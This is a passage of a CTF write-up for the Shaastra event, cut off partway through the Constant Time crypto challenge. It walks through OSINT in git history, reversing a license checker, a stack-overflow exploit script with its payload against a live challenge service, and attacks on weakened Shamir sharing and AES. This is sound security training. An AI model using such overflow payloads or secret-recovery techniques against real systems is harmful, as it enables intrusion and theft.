# Shaastra CTF Writeup — 7 Solves

> **Event:** Shaastra  
> **Date solved:** 18 December 2026  
> **Environment:** Windows host + WSL Ubuntu for Linux binaries  
> **Folder used:** `C:\Users\bened\Downloads\IIT-CTF\challenge`

## Summary

| # | Challenge | Category | Points | Flag |
|---|---|---:|---:|---|
| 1 | Judgment Day | OSINT | 279 | `Shaastra{end.of.the.world.secret}` |
| 2 | Bananino | Misc / Reverse Engineering | 222 | `Shaastra{k3y_g3n_m4k3s_m3_d1zzy}` |
| 3 | ERROR 404! | Pwn | 166 | `Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}` |
| 4 | Quorum | Crypto | 162 | `Shaastra{never.zero.is.never.random.c58e}` |
| 5 | Constant Time | Crypto | 154 | `Shaastra{no.inverse.no.nonlinearity.no.secret.a6d3}` |
| 6 | Torsion | Misc | 313 | `Shaastra{s3lf_r3wr1t1ng_0pc0d3s}` |
| 7 | Maze_puzzle | Misc | 59 | `Shaastra{y0u_3sc4p3d_th3_gl4d3_n0w_run_m4z3_runn3r}` |

## Tools used overall

| Tool | Used for | Challenges |
|---|---|---|
| WSL Ubuntu | Running Linux ELF binaries on Windows | Bananino, ERROR 404! |
| `file`, `strings` | Identifying binary type and readable strings | Bananino, ERROR 404! |
| `readelf`, `nm` | ELF headers, sections, symbols | Bananino, ERROR 404! |
| `objdump -d -M intel` | Disassembly / reversing the checker logic | Bananino, ERROR 404! |
| `python3` (stdlib only for first 3) | Solver scripts, payload generation, socket client | All 7 |
| `nc` / Python `socket` | Live maze service at `34.100.195.217:5002` | Maze_puzzle |
| `pip install pycryptodome` + provided `quorum.py` | GF(2^8) helpers and AES-GCM `unseal()` for the vault | Quorum |
| Provided `ctaes.py` (pure Python, no deps) | Broken "constant-time" AES-128 used to measure the affine linear map | Constant Time |
| Provided `befunge.py` + custom instrumented tracer | Befunge-93 execution, `g`/`p`/`~` event logging to reverse the self-modifying checker | Torsion |
| `git` | Cloning public repos, reading history, fetching a closed PR ref | Judgment Day |
| `gh` (GitHub CLI) | Read-only GitHub API queries: user, repos, PRs, PR commits/files | Judgment Day |
| PDF reader / `strings` | Reading the resume and its hyperlinks/metadata | Judgment Day |

> No pwntools, Ghidra, Radare2, or `checksec.py` was required for these solves. The
> first three scripts use only the Python standard library (`socket`, `struct`, etc.).
> The Quorum script additionally imports the challenge's own `quorum.py`, which
> needs PyCryptodome (`pip install pycryptodome`) for AES-GCM.

## WSL setup (used for the two binary challenges)

From PowerShell:

```powershell
wsl -d Ubuntu
```

Inside WSL, move to the challenge folder (Windows `C:\` is mounted under `/mnt/c`):

```bash
cd /mnt/c/Users/bened/Downloads/IIT-CTF/challenge
ls -l
```

> ⚠️ The `err` binary needs `GLIBC_2.38` (`__isoc23_scanf`). If your local WSL
> Ubuntu is older, it will fail to load locally with  
> `version 'GLIBC_2.38' not found` — that is OK; the live server for ERROR 404!
> runs a new enough glibc, and the exploit was validated directly against it.

---

# 1. osint / Judgment Day — 279 points

## Challenge description (as given)

> We're hiring, and this resume landed in our inbox. The candidate is a little too
> proud of a project he says he can't talk about. Before we call him in, find out
> what he's actually been building.
>
> Flag format: `Shaastra{...}`  
> Scope: only the attached resume and the accounts it links to. Everyone in this
> challenge is fictional. Do not contact, email or open issues/PRs against anyone
> or anything.

## Key observations from the resume

Reading `resume (1).pdf` gives four things that matter:

1. **Name / GitHub:** Dave Synthmort — `github.com/Dave-Synthmort`
2. **Date of birth:** `Born 29 Aug 1997`
3. **Secret project:** *Project TECHCOM* (internal, unreleased) at
   Cyberdyne Systems Research — "Details under NDA."
4. **Linked repos on the resume itself:** `lsm-kv` and `raft-lite` — both look
   innocent/decoy-level, but the GitHub account has more repos than the resume links.

Extracting the raw PDF links/metadata confirms the only outbound links are the
profile and those two repos (plus a `mailto:` — **do not mail it**):

```bash
strings "resume (1).pdf" | grep -iE 'github|mailto|uri'
```

## Step 1 — Enumerate the GitHub account (read-only API)

```bash
gh api users/Dave-Synthmort \
  --jq '{login,name,bio,company,location,blog,public_repos,created_at}'
```

Output (abridged):

```json
{
  "login": "Dave-Synthmort",
  "name": "Dave Synthmort",
  "bio": "Backend / distributed systems. Storage engines, consensus, boring infra.",
  "company": "Cyberdyne Systems Research",
  "location": "Cyberdyne Bay",
  "public_repos": 5
}
```

```bash
gh api "users/Dave-Synthmort/repos?per_page=100" \
  --jq '.[] | [.full_name, .description, .language] | @tsv'
```

```text
Dave-Synthmort/Dave-Synthmort      (profile README)
Dave-Synthmort/genesis             Goal-pursuing agent orchestrator. Plan, act, reflect, spawn.   Python
Dave-Synthmort/lsm-kv              Embedded LSM-tree key-value store in Rust                      Rust
Dave-Synthmort/raft-lite           Raft consensus in Go, from the paper                           Go
Dave-Synthmort/scheduler-utils     Cron parsing, next-run calculation and retry helpers           Python
```

### 📸 Screenshot to take
- `01a_resume_header.png` — resume top section showing name, GitHub link, DOB, and
  the TECHCOM bullet.
- `01b_gh_repos_list.png` — terminal output of the `users/.../repos` query showing
  all **5** repos, with `genesis` highlighted.

## Step 2 — Clone everything and read `genesis`

```bash
mkdir -p x && cd x
for r in Dave-Synthmort genesis lsm-kv raft-lite scheduler-utils; do
  git clone --quiet https://github.com/Dave-Synthmort/$r.git $r
done
```

`genesis/README.md` is the giveaway:

```markdown
# Genesis
> Formerly **TECHCOM** (internal codename). Renamed before the public README. Mostly.
A goal-pursuing agent orchestrator: plan, act, reflect, spawn more agents.
...
**Where are the release keys?** Sealed. See `genesis/vault.py`.
```

So **TECHCOM = genesis**, and the "release keys" are sealed in `genesis/vault.py`.

## Step 3 — Read the vault

```bash
cat genesis/genesis/vault.py
```

Relevant parts:

```python
"""Seal / unseal release keys so they never sit in plain text.
...
    python -m genesis.vault <key> [sealed:...]    # no blob: read TECHCOM_RELEASE_KEY from .env
"""
SALT = b"genesis/techcom"
ROUNDS = 200_000

def unseal(blob: str, key: str) -> str:
    """key: a date, DDMMYYYY. (Same one as always. Yes, I know.)"""
    ...
```

Two facts fall out:

- The sealed blob is expected in a `.env` file as `TECHCOM_RELEASE_KEY=sealed:...`.
- The unseal **key is a date in `DDMMYYYY` format** — "the same one as always".
  Combined with the resume, that is his birthday: **29 Aug 1997 → `29081997`**
  (also echoed by `DAY_ZERO = "1997-08-29T02:14:00"` in `genesis/config.py`).

### 📸 Screenshot to take
- `02_genesis_readme.png` — `genesis/README.md` showing "Formerly TECHCOM" and the
  FAQ line pointing to `vault.py`.
- `03_vault_py.png` — `vault.py` with the `unseal` docstring
  ("key: a date, DDMMYYYY") highlighted.

## Step 4 — Find the sealed blob (it is NOT on `main`)

Searching the current branches and all git objects for `sealed:` finds only the
*vault code itself* — no blob on `main`. The trick is the GitHub PRs:

```bash
gh api "repos/Dave-Synthmort/genesis/pulls?state=all&per_page=100" \
  --jq '.[] | {number,title,state,head:.head.ref,body}'
```

```json
{
  "number": 1,
  "title": "local dev config + settings loader",
  "state": "closed",
  "head": "local-config",
  "body": "Load settings from the environment for local runs. Adds `.env.example`."
}
```

PR #1 is **closed and unmerged** (`merged: false`). Its *net* diff vs `main`
looks clean — it only adds a harmless `.env.example`. But it has **3 commits**,
and the first two are the story:

```bash
gh api repos/Dave-Synthmort/genesis/pulls/1/commits \
  --jq '.[] | [.sha, .commit.message] | @tsv'
```

```text
7932ddb...  add local dev config
55a22ca...  oops
2412d26...  add .env.example and load settings from the environment
```

Fetch the PR head locally (read-only) and inspect *each* commit:

```bash
cd genesis
git fetch origin pull/1/head:refs/heads/pr1
git log --oneline pr1 -n 5
git show 7932ddbc2c6a258b5d9d38d05116d9297cb62faf   # "add local dev config"
git show 55a22ca54e5cc73f7f16ee9919d75c353f0ff798    # "oops"  (deletes .env)
```

Commit `7932ddb` contains the accidental `.env`:

```text
# TECHCOM release key, sealed with genesis.vault.
# key is the usual (the day it all started).
TECHCOM_RELEASE_KEY=sealed:1997082902140000d2a6c0de008849eae297b2ef60329a83ba6c300ea10642924b01e9c36f2d7d0376257c897b13a44d203382ae2da68c471d65bdee1e
```

The next commit ("oops") deletes `.env`, and the final commit replaces it with a
sanitised `.env.example` — which is why the PR's net diff looks innocent. The
secret survives in git history via `refs/pull/1/head`.

### 📸 Screenshot to take
- `04_pr1_page.png` — GitHub PR #1 page: closed, `local-config` branch, 3 commits.
- `05_git_show_env.png` — terminal `git show 7932ddb...` output showing the `.env`
  file and the full `TECHCOM_RELEASE_KEY=sealed:...` line.

## Step 5 — Unseal it

Using the vault module exactly as intended, with the birthday as the key:

```bash
cd genesis   # the cloned repo root, containing the genesis/ package
python3 -m genesis.vault 29081997 \
  "sealed:1997082902140000d2a6c0de008849eae297b2ef60329a83ba6c300ea10642924b01e9c36f2d7d0376257c897b13a44d203382ae2da68c471d65bdee1e"
```

Output:

```text
Shaastra{end.of.the.world.secret}
```

Equivalent script form (`solve_judgment_day.py`):

```python
from genesis.vault import unseal

blob = (
    "sealed:1997082902140000d2a6c0de008849eae297b2ef60329a83ba6c300"
    "ea10642924b01e9c36f2d7d0376257c897b13a44d203382ae2da68c471d65bdee1e"
)
key = "29081997"   # Born 29 Aug 1997 on the resume -> DDMMYYYY

print(unseal(blob, key))
# Shaastra{end.of.the.world.secret}
```

Run it from inside the cloned `genesis` repo so the `genesis` package imports:

```bash
python3 solve_judgment_day.py
```

### 📸 Screenshot to take
- `06_unseal_output.png` — terminal showing the exact
  `python3 -m genesis.vault 29081997 "sealed:..."` command and the printed flag.

## Dead ends (so you don't repeat them)

- Grepping `main` and all git objects for `sealed:` / long hex strings: **nothing**.
  The blob only exists in the closed PR's history.
- Reading the PR's final diff only: looks clean (`.env.example` with empty values).
  You must look at the PR's *individual commits*.
- Trying keys like `19970829` (YYYYMMDD): fails with `bad key` — the vault wants
  `DDMMYYYY`, i.e. `29081997`. The HMAC tag in `unseal` makes wrong keys fail loudly.

## Flag

```text
Shaastra{end.of.the.world.secret}
```

---

# 2. misc / Bananino — 222 points

## Challenge description (as given)

> We found a license checker on a retired server. It refuses to say what a valid
> key looks like, but it clearly knows. Find a key it accepts and see what it hands out.
>
> No server is involved. Everything you need is in the attached file.
> Run it on Linux or WSL: `chmod +x bananino && ./bananino`
>
> Rules: no network needed; do not brute-force the key space blindly — understand
> the program first. The flag is printed by the program itself.

## Step 1 — Identify and run it

```bash
cd /mnt/c/Users/bened/Downloads/IIT-CTF/challenge
file bananino
chmod +x bananino
echo test | ./bananino
```

```text
bananino: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically
          linked, interpreter /lib64/ld-linux-x86-64.so.2, stripped
Enter license key: Invalid key.
```

```bash
strings bananino | grep -iE 'license|key|reward|invalid'
```

```text
Enter license key:
Invalid key.
License accepted. Your reward:
```

Sole input source is stdin via `fgets` — the whole puzzle is in the binary.

### 📸 Screenshot to take
- `07_bananino_file_strings.png` — `file` output (PIE, stripped) plus `strings`
  output showing the three license messages.

## Step 2 — Disassemble `main`

```bash
objdump -d -M intel bananino
objdump -s -j .rodata bananino
```

The relevant code (PIE offsets; `main` at `0x123c`, charset helper at `0x1209`):

1. `fgets(buf, 0x40, stdin)`, strip trailing newline with `strcspn`.
2. **Length check:** `strlen(buf) == 0xc` → key must be **12 characters**.
3. **Charset check** (helper at `0x1209`), applied to all 12 chars — returns 1 only for:
   - `'A'..'Z'` (`0x41..0x5a`), or
   - `'0'..'9'` (`0x30..0x39`)
4. **Recurrence check** for `i = 0..10`, comparing against `.rodata` bytes at `0x2020`:

   ```c
   (3 * key[i] + key[i+1]) & 0xff == target[i]
   ```

   with `target = 29 ef 35 eb 49 2c e6 1b ea 31 24`.
5. **XOR check:** XOR of all 12 key bytes must equal `0x09`.
6. On success it prints the reward by decoding 32 bytes at `.rodata` `0x2040`:

   ```c
   flag[i] = enc[i] ^ key[i % 12] ^ (7 * i)     // low byte, i = 0..31
   ```

   (the `% 12` shows up in the assembly as the `0x2aaaaaab` multiply/shift
   division-by-12 idiom).

### 📸 Screenshot to take
- `08_bananino_objdump_main.png` — `objdump -d` output for `main`, ideally with the
  three checks annotated/circled: `cmp rax,0xc` (length), the helper call loop
  (charset), `cmp BYTE [rbp-0x61],al` against `[0x2020+i]` (recurrence), and
  `cmp BYTE [rbp-0x62],0x9` (XOR).
- `09_bananino_rodata.png` — `objdump -s -j .rodata` showing the target bytes at
  `0x2020` and the encoded flag bytes at `0x2040`.

## Step 3 — Solve the recurrence instead of brute force

`36^12` brute force is pointless, but the recurrence makes the key a chain:
given `key[0]`, each next char is forced by `key[i+1] = target[i] - 3*key[i] (mod 256)`.
Only 36 possible starting chars exist (`A-Z`, `0-9`), and each step must also land
back inside the allowed charset — that filters almost everything out.

`solve_bananino.py`:

```python
targets = [0x29, 0xef, 0x35, 0xeb, 0x49, 0x2c, 0xe6, 0x1b, 0xea, 0x31, 0x24]
allowed = set(range(0x41, 0x5B)) | set(range(0x30, 0x3A))   # A-Z, 0-9

solutions = []
for k0 in sorted(allowed):
    key = [k0]
    for t in targets:
        nxt = (t - 3 * key[-1]) & 0xFF
        if nxt not in allowed:
            break
        key.append(nxt)
    else:
        if len(key) == 12:
            x = 0
            for c in key:
                x ^= c
            if x == 0x09:
                solutions.append(bytes(key))

print(solutions)   # [b'R3V3RS3M4NGO']
key = solutions[0]

# Cross-check: decode the reward exactly like the binary does
enc = bytes.fromhex(
    "015c39473d046b1d771a327b590f0734"
    "7d4979a38bae8283c9c384bfece298e9"
)
flag = bytes(((enc[i] ^ key[i % 12]) ^ (7 * i)) & 0xFF for i in range(len(enc)))
print(flag.decode())
```

```bash
python3 solve_bananino.py
```

```text
[b'R3V3RS3M4NGO']
Shaastra{k3y_g3n_m4k3s_m3_d1zzy}
```

The unique key is **`R3V3RS3M4NGO`** (leetspeak for "reverse mango" — fitting).

### 📸 Screenshot to take
- `10_bananino_solver.png` — terminal running `solve_bananino.py`, showing the
  solver output `[b'R3V3RS3M4NGO']` and the decoded flag.

## Step 4 — Feed the key to the program itself

```bash
printf "R3V3RS3M4NGO\n" | ./bananino
```

```text
Enter license key: License accepted. Your reward: Shaastra{k3y_g3n_m4k3s_m3_d1zzy}
```

### 📸 Screenshot to take
- `11_bananino_accepted.png` — terminal showing the `printf ... | ./bananino`
  command and the full "License accepted. Your reward: ..." line with the flag.

## Dead ends

- Trying to run the ELF on Windows directly: impossible — needs Linux/WSL.
- Blind brute force: `36^12 ≈ 4.7e18` — the binary exits at the first failing
  check anyway, so understand the recurrence first (as the rules say).

## Flag

```text
Shaastra{k3y_g3n_m4k3s_m3_d1zzy}
```

---

# 3. pwn / ERROR 404! — 166 points

## Challenge description (as given)

> We found an internal authentication gate, but every time we try to log in with
> our username, the server just throws an ERROR 404! and shuts us out. Apparently
> only an administrator with the right access level can retrieve the secret file.
>
> Download the attached binary (`err`) to inspect how it works locally, then
> connect to the live service to get the flag: `nc 34.100.195.217 5001`

## Step 1 — Identify the binary

```bash
cd /mnt/c/Users/bened/Downloads/IIT-CTF/challenge
file err
nm err | grep -E ' main| vuln'
strings -a err | grep -iE 'username|flag|404|access'
```

```text
err: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
     interpreter /lib64/ld-linux-x86-64.so.2, with debug_info, not stripped
00000000004011f6 T main
000000000040120a T vuln
Enter your username:
flag.txt
y0u'v3 g0t 1t ! Fl@g: %s
flag.txt missing on server
Error 404 !
```

Useful facts:

- **Non-PIE** (`EXEC`, loaded at fixed `0x400000`) and **not stripped**, with
  symbols `main` / `vuln` and DWARF debug info naming `buffer`, `access_level`, `flag`.
- Compiled with `-fno-stack-protector` (visible in `.comment` via `strings err`),
  so a stack overflow will not trip a canary check.

### 📸 Screenshot to take
- `12_err_file_symbols.png` — `file err` output (non-PIE, not stripped) and the
  `nm` lines for `main`/`vuln`, plus the `strings` lines for the prompt/flag/404.

## Step 2 — Reverse `vuln()`

```bash
objdump -d -S -M intel err
```

Reconstructed logic of `vuln()` at `0x40120a`:

```c
void vuln(void) {
    int access_level = 0;          // [rbp-0x4]
    char buffer[...];              // [rbp-0x50]
    printf("Enter your username: ");
    fflush(stdout);
    scanf("%s", buffer);           // <-- unbounded %s: the bug
    if (access_level == 1337) {    // cmp DWORD PTR [rbp-0x4], 0x539
        FILE *f = fopen("flag.txt", "r");
        ...
        printf("y0u'v3 g0t 1t ! Fl@g: %s\n", flag);
    } else {
        puts("Error 404 !");
    }
}
```

Key assembly:

```asm
40125e: cmp DWORD PTR [rbp-0x4], 0x539   ; access_level == 1337 ?
401265: jne 4012e0                        ; else "Error 404 !"
```

Offset arithmetic:

```text
buffer       at rbp-0x50
access_level at rbp-0x04
distance     = 0x50 - 0x04 = 0x4c = 76 bytes
```

So: send **76 filler bytes**, then overwrite `access_level` with
**1337 = `0x539`** in little-endian (`39 05 00 00`).

Notes on the payload bytes:

- `scanf("%s")` stops only at whitespace/EOF. `0x39` (`9`), `0x05`, and `0x00`
  are all non-whitespace, so the null bytes in `1337` are stored into the buffer
  correctly when sent over a socket.
- `scanf` also appends a terminating NUL one byte past our payload (landing on
  the saved-RBP low byte). That is harmless here: the flag is printed *before*
  the function returns.

### 📸 Screenshot to take
- `13_err_objdump_vuln.png` — `objdump -d -M intel err` for `vuln`, with these
  lines visible/highlighted: the `scanf` call with `lea rax,[rbp-0x50]`, and
  `cmp DWORD PTR [rbp-0x4],0x539` followed by the `jne` to "Error 404 !".

## Step 3 — Exploit the live service

`nc` alone is awkward for sending raw `\x00` bytes, so use a tiny stdlib-only
Python socket script (`solve_error404.py`):

```python
import socket, struct

HOST, PORT = "34.100.195.217", 5001

# 76 bytes to reach access_level at [rbp-0x4], then 1337 little-endian
payload = b"A" * 76 + struct.pack("<I", 1337)
assert len(payload) == 80

s = socket.create_connection((HOST, PORT), timeout=5)
s.settimeout(3)
print(s.recv(4096).decode(errors="replace"), end="")   # "Enter your username: "
s.sendall(payload + b"\n")

out = b""
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        out += chunk
except socket.timeout:
    pass

print(out.decode(errors="replace"))
s.close()
```

```bash
python3 solve_error404.py
```

```text
Enter your username:
y0u'v3 g0t 1t ! Fl@g: Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
```

### 📸 Screenshot to take
- `14_error404_exploit_run.png` — terminal running `python3 solve_error404.py`
  showing the prompt and the full server response containing the flag
  (this one screenshot can serve as both the exploit proof and the flag shot).
- Optional alternative shot: `14b_error404_nc.png` — a plain
  `nc 34.100.195.217 5001` session showing the prompt → `Error 404 !` behaviour
  with a normal username (good "before" picture).

## Dead ends / gotchas

- **Local run fails on this WSL install:** `./err` aborts with
  `version 'GLIBC_2.38' not found (required by ./err)` because the binary was
  built against a newer glibc (`__isoc23_scanf@GLIBC_2.38`) than the local WSL
  Ubuntu provides. The offset/logic from disassembly is still valid, and the
  same payload works unchanged against the live server. (On a newer Ubuntu
  24.04+ you can also test locally with a dummy `flag.txt`.)
- Typing the payload by hand in `nc` won't send the `\x00\x00` bytes reliably —
  always send binary payloads from Python (`struct.pack`) or pwntools.

## Flag

```text
Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
```

---

# 4. crypto / Quorum — 162 points

## Challenge description (as given)

> The prize vault key is split between five custodians. Any three of them can
> open the vault; two on their own should learn nothing. To be extra careful,
> the shares are dealt again every hour. Meera and Kabir kept every share they
> were ever given, and nobody else is willing to help. Open the vault anyway.
>
> Flag format: `Shaastra{...}` (case-sensitive)

## Step 1 — Unpack and inventory

```bash
cd /mnt/c/Users/bened/Downloads/IIT-CTF/challenge
unzip -l c3_quorum.zip
mkdir -p /tmp/quorum && unzip -o c3_quorum.zip -d /tmp/quorum
cd /tmp/quorum
ls -l
head -5 shares_meera.csv
head -5 shares_kabir.csv
wc -l shares_meera.csv shares_kabir.csv
xxd vault.enc | head
```

```text
Archive:  c3_quorum.zip
     2767  quorum.py
    76666  shares_meera.csv
    76666  shares_kabir.csv
      140  vault.enc
hour,x,share
1,2,9080b43ca7cef5fb0410ee543d1e8b2dde38fbcb3ffadf42c1a15d51862f88a6
2,2,965810940a8c9152905b972ef3842d3b40c9c1d7e49f78abb0d696e36664c7a3
...
hour,x,share
1,5,600ab71485fdc2f63cffa8fc500df2bea36e9a00ca6dd7f7c12dd4c7a094850c
2,5,4f0de75a10497d929ebb612742d20c54ab56bcfdf76bb3fdccd6d380c602cf1f
...
```

Key facts:

- Meera is custodian **`x=2`**, Kabir is custodian **`x=5`** — in *every* row.
- Each CSV has **1080 hourly shares** (`hour` 1..1080), each share is a
  **32-byte hex string** (64 hex chars) — one byte per vault-key byte.
- `vault.enc` is 140 bytes = `nonce(12) || tag(16) || ciphertext(112)` for
  AES-256-GCM (see `seal()`/`unseal()` in `quorum.py`), so the recovered
  32-byte vault key must pass the GCM tag check — a built-in verifier.

### 📸 Screenshot to take
- `15_quorum_zip_contents.png` — `unzip -l c3_quorum.zip` listing the 4 files,
  plus `ls -l` after extraction.
- `16_quorum_shares_csv.png` — `head -5` of both CSVs (Meera `x=2`, Kabir `x=5`)
  and the `wc -l` output (1081 lines incl. header = 1080 hours each).

## Step 2 — Read `quorum.py`: Shamir 3-of-5, re-dealt hourly

```bash
cat quorum.py
```

What matters:

```python
THRESHOLD = 3
CUSTODIANS = (1, 2, 3, 4, 5)
# ...
def deal(key: bytes):
    """Split the key with fresh randomness. Returns {custodian: share}."""
    shares = {x: bytearray() for x in CUSTODIANS}
    for byte in key:
        coeffs = [byte] + [1 + secrets.randbelow(255) for _ in range(THRESHOLD - 1)]
        for x in CUSTODIANS:
            shares[x].append(poly_eval(coeffs, x))
    return {x: bytes(s) for x, s in shares.items()}
```

Per key byte, per hour `h`, in GF(2⁸) with the AES polynomial `0x11b`
(addition = XOR):

```text
f_h(x) = K ⊕ a_h·x ⊕ b_h·x²,        f_h(0) = K  (the vault-key byte)
```

Changelog in the file header:

```text
1.1  shares are dealt again every hour ... The vault key itself stays the same.
1.2  fix from the audit: some deals could be opened with fewer than three
     shares. Every deal now really needs three.
```

That "fix" is the vulnerability. Normal Shamir security ("two shares learn
nothing") needs `a_h, b_h` uniform over **all** of GF(2⁸) — including `0`.
But `deal()` deliberately generates:

```python
1 + secrets.randbelow(255)   # uniform over 1..255  ->  a_h ≠ 0 and b_h ≠ 0, always
```

Forcing the coefficients to be non-zero prevents a degree-drop (which would
let <3 shares open a deal), but it also *biases* every hourly deal: most
candidate key bytes become **provably impossible** once you have many hours.

### 📸 Screenshot to take
- `17_quorum_deal_nonzero.png` — `quorum.py` zoomed on `deal()`, highlighting
  `coeffs = [byte] + [1 + secrets.randbelow(255) ...]` and the 1.1/1.2 changelog.

## Step 3 — The math: two shares + "a,b ≠ 0" excludes 2 key values per hour

Meera (`x=2`) and Kabir (`x=5`) for one hour, one byte position `j`:

```text
y2 = K ⊕ a·2 ⊕ b·(2²)        2² = 4  in GF(2⁸)
y5 = K ⊕ a·5 ⊕ b·(5²)        5² = 17 in GF(2⁸)   (5 = x²+1, squared = x⁴+1 = 17)
```

XOR the two equations to eliminate `K`:

```text
y2 ⊕ y5 = a·(2⊕5) ⊕ b·(4⊕17) = a·7 ⊕ b·21
```

Now ask: *for which candidate `K` could this hour's pair (y2, y5) have come
from a legal deal (`a≠0, b≠0`)?* Solving the 2×2 system for a candidate `K`
gives unique `(a, b)`. Exactly one candidate `K` would force `a = 0`, and
exactly one would force `b = 0`. Both are impossible under `deal()`, so both
can be **discarded**:

```text
If b were 0:  a = (y2⊕y5)/7,        K_b0 = y2 ⊕ a·2     -> impossible K
If a were 0:  b = (y2⊕y5)/21,       K_a0 = y2 ⊕ b·4     -> impossible K
```

(`/` is GF division: `mul(a, inv(b))`, using `gmul`/`ginv` from `quorum.py`.)

One hour alone barely helps (254 of 256 candidates survive) — and a *single*
hour gives Meera+Kabir nothing, as advertised. But they kept **1080 independent
hours** for the *same* `K`, so intersect the exclusions hour after hour,
byte position by byte position:

```text
expected wrong survivors per byte ≈ 255 · (254/256)^1080 ≈ 0.055
```

so the true byte is the unique survivor with overwhelming probability — and
the AES-GCM tag on `vault.enc` then *proves* the recovered key is right.

## Step 4 — Solver (`solve_quorum.py`, save it next to `quorum.py`)

Prerequisite (the challenge's own `quorum.py` needs it):

```bash
pip install pycryptodome
```

```python
#!/usr/bin/env python3
"""Quorum (3-of-5 Shamir) solve.

Meera (x=2) and Kabir (x=5) kept a share from every hourly re-deal.
Each hour uses fresh coefficients a, b for every key byte, but deal()
forces a, b != 0. For one hour that excludes exactly two candidate
key-byte values: the K that would need a == 0, and the K that would
need b == 0. Intersecting over 1080 hours leaves only the true byte.
"""
import csv
import pathlib
import sys

sys.path.insert(0, str(pathlib.Path(__file__).parent))
from quorum import ginv, gmul, unseal

BASE = pathlib.Path(__file__).parent

def load(name):
    rows = {}
    with open(BASE / name, newline="") as f:
        for row in csv.DictReader(f):
            rows[int(row["hour"])] = (int(row["x"]), bytes.fromhex(row["share"]))
    return rows

meera = load("shares_meera.csv")   # x = 2
kabir = load("shares_kabir.csv")   # x = 5
assert set(meera) == set(kabir)
assert all(x == 2 for x, _ in meera.values())
assert all(x == 5 for x, _ in kabir.values())
hours = sorted(meera)
print(f"hours {hours[0]}..{hours[-1]} count={len(hours)} share_len={len(meera[hours[0]][1])}")

def gf_div(a, b):
    return gmul(a, ginv(b))

# In GF(2^8) / 0x11b: 2^2 = 4 and 5^2 = 17
assert gmul(2, 2) == 4 and gmul(5, 5) == 17

candidates = [set(range(256)) for _ in range(32)]  # one set per vault-key byte

for h in hours:
    y2s = meera[h][1]
    y5s = kabir[h][1]
    for j in range(32):
        y2, y5 = y2s[j], y5s[j]
        d = y2 ^ y5
        # K that would force b == 0:  a = d/(2^5), then K = y2 ^ a*2
        k_if_b0 = y2 ^ gmul(gf_div(d, 2 ^ 5), 2)
        # K that would force a == 0:  b = d/((2^2)^(5^2)), then K = y2 ^ b*(2^2)
        k_if_a0 = y2 ^ gmul(gf_div(d, 4 ^ 17), 4)
        candidates[j].discard(k_if_b0)
        candidates[j].discard(k_if_a0)
    if h in (1, 10, 100, 500, 1080):
        sizes = [len(c) for c in candidates]
        print(f"after hour {h:4d}: min={min(sizes)} max={max(sizes)} avg={sum(sizes)/len(sizes):.2f}")

print("final candidate counts:", [len(c) for c in candidates])
assert all(len(c) == 1 for c in candidates)
key = bytes(next(iter(c)) for c in candidates)
print("vault key:", key.hex())
print(unseal((BASE / "vault.enc").read_bytes(), key).decode())
```

Run it from the extracted folder:

```bash
python3 solve_quorum.py
```

Output:

```text
hours 1..1080 count=1080 share_len=32
after hour    1: min=254 max=255 avg=254.03
after hour   10: min=236 max=241 avg=236.84
after hour  100: min=107 max=126 avg=117.78
after hour  500: min=2 max=10 avg=6.22
after hour 1080: min=1 max=1 avg=1.00
final candidate counts: [1, 1, 1, ... , 1]        # all 32 bytes unique
vault key: 26974403911edd1dd5a2bbbe529716838a31412a8ecc058df622e15d4d327a23
PRIZE VAULT // release code
code: Shaastra{never.zero.is.never.random.c58e}
Change the code after the ceremony.
```

`unseal()` is AES-GCM `decrypt_and_verify`, so a wrong key raises `ValueError`
— a clean tag check here cryptographically confirms the recovered key/flag.

### 📸 Screenshot to take
- `18_quorum_solver_output.png` — full terminal run of `python3 solve_quorum.py`
  (candidate-shrinkage lines + recovered key + vault plaintext with the flag).

## Dead ends / gotchas

- **`quorum.py open` needs 3 shares from the *same* hour** — Meera+Kabir only
  ever give 2 per hour, so the provided CLI can never open the vault directly.
  That is precisely the "two should learn nothing" design being bypassed.
- Mixing shares across hours as if they were one deal (e.g. Meera hour 1 +
  Kabir hour 2 + a guessed third share): meaningless — each hour has fresh
  `a_h, b_h`, only `K` carries over.
- Treating `a, b` as uniform over GF(2⁸): then the intersection below would be
  wrong to exclude anything. The whole attack rests on reading `deal()` and
  noticing `1 + secrets.randbelow(255)` *excludes zero*.
- Square in GF(2⁸): `5² = 17`, not `25` — integer arithmetic does not apply;
  always use the file's `gmul()` (AES polynomial `0x11b`).
- PyCryptodome missing (`ModuleNotFoundError: No module named 'Crypto'`):
  `pip install pycryptodome` fixes it; the GF/candidate math itself is stdlib-only.

## Flag

```text
Shaastra{never.zero.is.never.random.c58e}
```

---

# 5. crypto / Constant Time — 154 points

## Challenge description (as given)

> After a cache-timing audit, an engineer rewrote AES so the S-box is computed
> with bit operations instead of a lookup table. They also removed "the slow
> part". The team encrypted a public memo and the prize-vault code with the new
> library and the same key. The key is gone, but the files are not.
>
> Flag format: `Shaastra{...}` (case-sensitive)

## Step 1 — Unpack and inventory

```bash
unzip -l c2_constant_time.zip
mkdir -p /tmp/ct && unzip -o c2_constant_time.zip -d /tmp/ct
cd /tmp/ct
ls -l
cat memo.txt
xxd memo.txt.enc | head
xxd vault.txt.enc | head
```

```text
 ctaes.py       (3426 bytes)  -- the broken AES library
 memo.txt       (172 bytes)   -- known plaintext
 memo.txt.enc   (176 bytes)   -- same key, ECB + PKCS#7 (11 blocks)
 vault.txt.enc  (112 bytes)   -- target ciphertext (7 blocks)
```

### 📸 Screenshot to take
- `19_ct_zip_contents.png` — `unzip -l` output + `ls -l` showing all 4 files.
- `20_ct_memo.png` — `cat memo.txt` (the known plaintext).

## Step 2 — Read `ctaes.py`: the inversion is gone

```python
# Changelog (from the commit message):
#   ... I dropped the GF(2^8) inversion step too - it was the slow part, and the
#   affine transform alone already scrambles the bits nicely. Everything else
#   is textbook AES-128.

def sbox(x):
    # AES affine transform: b ^ rotl(b,1) ^ rotl(b,2) ^ rotl(b,3) ^ rotl(b,4) ^ 0x63
    return x ^ rotl8(x, 1) ^ rotl8(x, 2) ^ rotl8(x, 3) ^ rotl8(x, 4) ^ 0x63
```

